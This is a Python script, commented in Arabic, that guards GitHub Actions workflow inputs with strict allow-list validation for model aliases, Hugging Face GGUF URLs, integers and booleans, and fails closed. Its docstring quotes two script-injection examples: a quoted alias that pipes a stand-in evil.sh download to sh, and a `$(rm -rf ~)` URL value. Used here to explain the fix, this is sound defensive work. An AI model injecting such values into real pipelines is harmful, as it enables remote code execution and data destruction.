#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""gha_input_guard.py — حارس مدخلات التشغيل لسير GitHub Actions (دفعة 22 — إغلاق ملاحظة مراجعة R1-الأمن)
=====================================================================================================
المشكلة المُصلَحة (ملاحظة المراجعة على الالتزامين 79bd144/ab79f234 والملفات المرتبطة):
مدخلات workflow_dispatch كانت تُمرَّر إلى خطوات الشل بالاستبدال القالبي `${{ inputs.x }}`
داخل نص الأمر — مثل: curl ... "${{ inputs.hf_file_url }}" و --alias "${{ inputs.model_alias }}".
الاستبدال القالبي يحدث قبل تحليل الشل، فأي مدخل يحمل محارف شل فعّالة يُنفَّذ كأمر —
مثل alias بقيمة `a"; curl evil.sh | sh #` أو hf_file_url بقيمة `$(rm -rf ~)` —
وهذا حقن أوامر شل عبر مدخلات التشغيل (نمط «script injection» الموثق في وثائق GitHub
بعنوان «Understanding the risk of script injections» — الحل الموصى لديها: متغيرات بيئة).

القواعد الحاكمة لهذا الملف (دفعة 22):
  1) مدخلات التشغيل غير موثوقة — تصل الشل حصرًا عبر متغيرات بيئة (env: على الخطوة)
     ثم تُقتبس "$VAR" — لا استبدال قالبي داخل نص الشل أبدًا (لا في روابط ولا وسائط
     ولا رسائل الالتزام ولا مقارنات).
  2) التحقق قوائم-سماح صارمة (أنماط كاملة fullmatch) لا قوائم-منع — قوائم المنع قابلة للتجاوز.
  3) فشل التحقق = خروج 1 فورًا قبل أي تنزيل أو تشغيل (فشل مغلق — لا صمت ولا مسار ناجح بغياب دليل).
  4) الروابط تُقبل حصرًا من المضيف huggingface.co بمسار /resolve/<rev>/…​.gguf — بلا
     استعلامات ولا ترميز نسب مئوية ولا اجتياز مسار — قبل خطوة التنزيل (ملاحظة المراجعة:
     تحقّق من الروابط والمدخلات قبل التنزيل والتشغيل).

الاستخدام (من داخل خطوة السير — القيم عبر env حصرًا):
    python3 scripts/gha_input_guard.py --profile r1-speed-smoke
    python3 scripts/gha_input_guard.py --profile m2-battery-gguf
    python3 scripts/gha_input_guard.py --profile m2-kaggle-battery
  كود الخروج: 0 = مدخلات كلها موثوقة · 1 = مدخل مرفوض/مفقود (رسالة ::error تفصيلية للسجل).

هذا الملف لا يغيّر أي عتبة قياس أو قاعدة اختيار — حارس مدخلات أمني صرف (R-35: بلا أسرار).
الاختبار الدائم المرتبط: scripts/test_gha_input_guard.py — محاولات حقن الأوامر والمدخلات
غير الصالحة (فشل إلزامي) + الفحص البنيوي للسير الثلاثة (صفر تعبيرات قالبية داخل نصوص
الشل + خطوة التحقق قبل التنزيل/التشغيل + تطابق الملفات التعريفية مع مدخلات السير).
"""
import argparse
import os
import re
import sys

# ---------------- قوائم السماح الصارمة (أنماط كاملة — fullmatch حصرًا) ----------------

# وسم النموذج في الأدلة/الوسائط: ASCII أبجدي-رقمي مع . _ - فقط، 1-64 محرفًا، لا فراغات
# ولا محارف شل فعّالة (؛ $ ` " ' | & \n \t … إلخ مرفوضة بنيويًا بالنمط نفسه).
ALIAS_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$")

# رابط ملف GGUF عام من HF: https://huggingface.co/<owner>/<repo>/resolve/<rev>/[path/]<file>.gguf
# النمط يقيد المحارف والمسار — ويُستكمل بفحص قطع المسار (.. و. ) والنسبة المئوية أسفله.
HF_GGUF_URL_RE = re.compile(
    r"^https://huggingface\.co/"
    r"[A-Za-z0-9][A-Za-z0-9._-]{0,127}/"          # owner
    r"[A-Za-z0-9][A-Za-z0-9._-]{0,127}/"           # repo
    r"resolve/"
    r"[A-Za-z0-9][A-Za-z0-9._-]{0,127}/"           # revision (main / SHA / tag)
    r"(?:[A-Za-z0-9._-]{1,127}/)*"                  # مجلدات فرعية اختيارية
    r"[A-Za-z0-9][A-Za-z0-9._-]{0,127}\.gguf$"      # اسم ملف GGUF
)

INT_RE = re.compile(r"^[0-9]{1,10}$")
BOOL_VALUES = ("true", "false")
MAX_URL_LEN = 512


def validate_alias(value):
    """وسم النموذج — قائمة سماح: ^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$ (المستخدم فعلًا في الأدلة)."""
    v = "" if value is None else str(value)
    if not ALIAS_RE.fullmatch(v):
        return False, ("rejected: alias must match ^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$ "
                       "(ASCII letters/digits/._- only, 1-64 chars — no spaces, quotes, "
                       "substitutions, pipes or any shell-active characters)")
    return True, "ok"


def validate_hf_gguf_url(value):
    """رابط GGUF من HF — المضيف مقيد والمسار نمط resolve/**.gguf بلا استعلامات ولا ترميز ولا اجتياز."""
    v = "" if value is None else str(value)
    if len(v) > MAX_URL_LEN:
        return False, f"rejected: url longer than {MAX_URL_LEN} chars"
    if not HF_GGUF_URL_RE.fullmatch(v):
        return False, ("rejected: url must be exactly "
                       "https://huggingface.co/<owner>/<repo>/resolve/<rev>/[path/]<file>.gguf "
                       "— https only, host pinned to huggingface.co, no query strings, no "
                       "fragments, no percent-encoding, no credentials, no shell-active characters")
    path = v[len("https://huggingface.co/"):]
    segments = [s for s in path.split("/") if s]
    if any(s in (".", "..") for s in segments):
        return False, "rejected: path traversal segment ('.' or '..') is not allowed"
    if any("%" in s for s in segments):
        return False, "rejected: percent-encoded characters are not allowed"
    return True, "ok"


def validate_int(value, lo, hi):
    """عدد صحيح داخل مجال معلن — أرقام ASCII حصرًا (لا إشارة ولا فاصلة عشرية ولا حساب شل)."""
    v = "" if value is None else str(value)
    if not INT_RE.fullmatch(v):
        return False, "rejected: value must be plain ASCII digits (no signs, no expressions)"
    n = int(v)
    if not (lo <= n <= hi):
        return False, f"rejected: value {n} out of allowed range [{lo}, {hi}]"
    return True, "ok"


def validate_bool(value):
    """قيمة منطقية حرفية — 'true' أو 'false' حصرًا."""
    v = "" if value is None else str(value)
    if v not in BOOL_VALUES:
        return False, "rejected: value must be exactly 'true' or 'false'"
    return True, "ok"


VALIDATORS = {
    "alias": lambda v: validate_alias(v),
    "hf_gguf_url": lambda v: validate_hf_gguf_url(v),
    "bool": lambda v: validate_bool(v),
}

# ---------------- الملفات التعريفية للسير (مطابقة لمدخلات workflow_dispatch حرفيًا) ----------------
# القاعدة: أي مدخل جديد في سير مسجل يستوجب تحديث الملف التعريفي هنا —
# والاختبار الدائم test_gha_input_guard.py يفحص هذا التطابق آليًا (فشل مغلق عند أي انحراف).
# المتغير الفارغ يُعامل بالقيمة المعلنة default (مطابقة سلوك defaults في workflow_dispatch) —
# والمطلوب بلا افتراضي يرفض عند غيابه (لا نجاح بغياب دليل).

PROFILES = {
    "r1-speed-smoke": {
        "MODEL_ALIAS": {"kind": "alias", "required": True},
        "HF_FILE_URL": {"kind": "hf_gguf_url", "required": True},
        "N_CTX": {"kind": "int", "required": True, "default": "4096", "min": 512, "max": 32768},
        "WALL_CAP_MIN": {"kind": "int", "required": True, "default": "30", "min": 1, "max": 75},
    },
    "m2-battery-gguf": {
        "MODEL_ALIAS": {"kind": "alias", "required": True},
        "HF_FILE_URL": {"kind": "hf_gguf_url", "required": True},
        "N_CTX": {"kind": "int", "required": True, "default": "4096", "min": 512, "max": 32768},
        "BATTERY_MAX_TOKENS": {"kind": "int", "required": True, "default": "320", "min": 64, "max": 4096},
        "PROBES_MAX_TOKENS": {"kind": "int", "required": True, "default": "420", "min": 64, "max": 8192},
    },
    "m2-kaggle-battery": {
        "MODEL_KEY": {"kind": "alias", "required": True},
        "FULL_162": {"kind": "bool", "required": True, "default": "false"},
        "COLLECT_ONLY": {"kind": "bool", "required": True, "default": "false"},
        "BATTERY_MAX_TOKENS": {"kind": "int", "required": True, "default": "2048", "min": 256, "max": 8192},
        "PROBES_MAX_TOKENS": {"kind": "int", "required": True, "default": "2560", "min": 256, "max": 10240},
        "N_CTX": {"kind": "int", "required": True, "default": "4096", "min": 512, "max": 32768},
        "MAX_WAIT_MINUTES": {"kind": "int", "required": True, "default": "300", "min": 1, "max": 360},
    },
    # (دفعة 25) سير m3-canary-jais32b: مدخلان حصرًا — كل شيء آخر ثابت في النواة نفسها
    # (النموذج والإعدادات داخل m3_canary_jais32b.py — لا مدخلات حرة إلى الشل)
    # (مراجعة دفعة 32 المستقلة 2026-12-06: سقف الانتظار 340 لا 360 — حد تنفيذ
    #  المهام على مشغلات GitHub المستضافة 6س (360د) من بدء المهمة لا من بدء
    #  خطوة النواة. ثم مراجعة ميزانية الوقت 2026-12-06 نفسها: صار هذا الحد
    #  **دفاعًا ثانيًا** — الضمان البنيوي صار الموعد النهائي المُرتكز ببدء
    #  الوظيفة في m3_canary_push_run.py (min(سقف الإعداد، بدء الوظيفة +
    #  360 − احتياطي الذيل)) مع فصل الجمع في وظيفة مستقلة بميزانية كاملة
    #  (مراجعة time-budget-review-2026-12-06.md) — يبقى 340 حدًا معقولًا
    #  للسقف من بدء المراقبة فوقه يعمل الارتكاز)
    "m3-canary": {
        "COLLECT_ONLY": {"kind": "bool", "required": True, "default": "false"},
        "MAX_WAIT_MINUTES": {"kind": "int", "required": True, "default": "330", "min": 1, "max": 340},
    },
    # (دفعة 40) سير t3-full-eval-jais32b: أربعة مدخلات حصرًا — الذراع وcollect_only
    # وسقف الانتظار وعتبة بوابة الحصة (0 = افتراض نموذج التكلفة المقيس للذراع —
    # تُطبق البوابة الحية داخل المنسق قبل أي دفع). كل شيء آخر ثابت في النواة
    # نفسها (t3_full_eval_jais32b.py — لا مدخلات حرة إلى الشل).
    # (دفعة 41) صار معنى min_quota_hrs: تجاوز الحد الأدنى «لوحدة العمل المفيدة
    # الآمنة» (base 1.45 · adapter 0.85 من الوتائر المقيسة) — لا عتبة اكتمال
    # الذراع (14/5 التاريخية)؛ البوابة تبني ميزانية التشغيل من الحصة الحية
    # المتاحة وتحقنها في النواة (توقف بلطف قبل حافة الحصة).
    "t3-full-eval": {
        "ARM": {"kind": "alias", "required": True, "default": "base"},
        "COLLECT_ONLY": {"kind": "bool", "required": True, "default": "false"},
        "MAX_WAIT_MINUTES": {"kind": "int", "required": True, "default": "330", "min": 1, "max": 340},
        "MIN_QUOTA_HRS": {"kind": "int", "required": True, "default": "0", "min": 0, "max": 30},
    },
    # (دفعة 52 — جولة المراجعة الثانية) سير b51-mitigation-probe: كان يستعير
    # ملف m3-canary التعريفي (مدخلان) فكان GATE_ONLY يمر بلا تحقق أصلًا
    # (مدخل منطقي حر خارج قوائم السماح — خطوة التحقق الثانية في وظيفة
    # الجمع لم تكن تراه أصلًا). الآن ملف تعريفي خاص به بمدخلاته الثلاثة
    # حرفيًا + قاعدة تقاطع ترفض اجتماع gate_only وcollect_only (أسفله).
    "b51-mitigation-probe": {
        "GATE_ONLY": {"kind": "bool", "required": True, "default": "false"},
        "COLLECT_ONLY": {"kind": "bool", "required": True, "default": "false"},
        "MAX_WAIT_MINUTES": {"kind": "int", "required": True, "default": "200", "min": 1, "max": 340},
    },
}

# (دفعة 52 — جولة المراجعة الثانية) قواعد التقاطع بين المدخلات المنطقية:
# اجتماع قيمتين «true» حرفيًا في تركيبة موقوفة يُرفض برسالة صريحة قبل أي
# تفاعل مع Kaggle (خطوة التحقق تسبق تثبيت kaggle CLI في الوظيفتين) —
# فشل مغلق: لا يكفي أن تكون كل قيمة صالحة وحدها ليعبر التركيب.
PROFILE_EXCLUSIVES = {
    # سير b51: وضع فحص الحصة (gate_only — قراءة-فقط ثم انتهاء ناجح) لا
    # يجتمع مع وضع الجمع (collect_only — بلا قراءة حصة أصلًا بفصل دفعة 43).
    # الاجتماع كان يجعل وظيفتي السير تتخطيان بنيويًا (monitor ب!collect_only
    # وcollect ب!gate_only) فينتهي التشغيل أخضر بلا فحص حصة — علة هذه الجولة.
    "b51-mitigation-probe": (("GATE_ONLY", "COLLECT_ONLY"),),
}


def validate_profile(profile_name, env=None):
    """تحقق من كل متغيرات الملف التعريفي ضد قوائم السماح — يرجع قائمة أخطاء تفصيلية (فارغة = نجاح).

    env=None يعني بيئة العملية الحالية (وضع CLI) — وتمرير قاموس يستخدمه الاختبار الدائم
    في وضع مكتبة (بلا آثار جانبية على بيئة العملية). تحقق القيم المنطقية حرفيًا
    ('true'/'false' حصرًا) ثم قواعد التقاطع (PROFILE_EXCLUSIVES) على القيم
    المحلولة بعد الافتراضات — فالتركيبة الموقوفة تُرفض صراحة لا صمتًا."""
    env = os.environ if env is None else env
    errors = []
    resolved = {}
    for var, spec in PROFILES[profile_name].items():
        raw = env.get(var, "")
        if raw == "" or raw is None:
            if spec.get("default") is not None:
                raw = str(spec["default"])
            elif spec.get("required"):
                errors.append(f"{var}: required input is missing/empty")
                continue
            else:
                continue
        resolved[var] = str(raw)
        if spec["kind"] == "int":
            ok, why = validate_int(raw, spec["min"], spec["max"])
        else:
            ok, why = VALIDATORS[spec["kind"]](raw)
        if not ok:
            errors.append(f"{var}={raw!r} {why}")
    for group in PROFILE_EXCLUSIVES.get(profile_name, ()):
        if all(resolved.get(v) == "true" for v in group):
            errors.append(
                "combination rejected: " + " + ".join(group) + " are mutually "
                "exclusive (gate_only is read-quota-then-stop and collect_only "
                "never reads quota by design) — choose exactly one mode; the run "
                "fails closed here, before any Kaggle interaction (this guard step "
                "precedes the kaggle CLI install)")
    return errors


def main():
    ap = argparse.ArgumentParser(description="حارس مدخلات التشغيل لسير GitHub Actions — قوائم سماح صارمة (دفعة 22)")
    ap.add_argument("--profile", choices=sorted(PROFILES),
                    help="اسم الملف التعريفي المطابق للسير (مدخلات workflow_dispatch حرفيًا)")
    ap.add_argument("--list", action="store_true", help="اعرض الملفات التعريفية ومتغيراتها")
    args = ap.parse_args()

    if args.list:
        for name, spec in sorted(PROFILES.items()):
            print(name + ": " + ", ".join(f"{k}({v['kind']})" for k, v in spec.items()))
        sys.exit(0)
    if not args.profile:
        ap.error("--profile مطلوب (استخدم --list لعرض المتاح)")

    errors = validate_profile(args.profile)
    if errors:
        for e in errors:
            print(f"::error::gha-input-guard [{args.profile}] {e}")
        print(f"[guard] FAIL — {len(errors)} rejected input(s) for profile {args.profile}; "
              "no download or execution will proceed (fail-closed)")
        sys.exit(1)
    print(f"[guard] OK — profile {args.profile}: all inputs valid (allow-listed; values reached the "
          "shell only via environment variables and were validated before any download/run)")
    sys.exit(0)


if __name__ == "__main__":
    main()
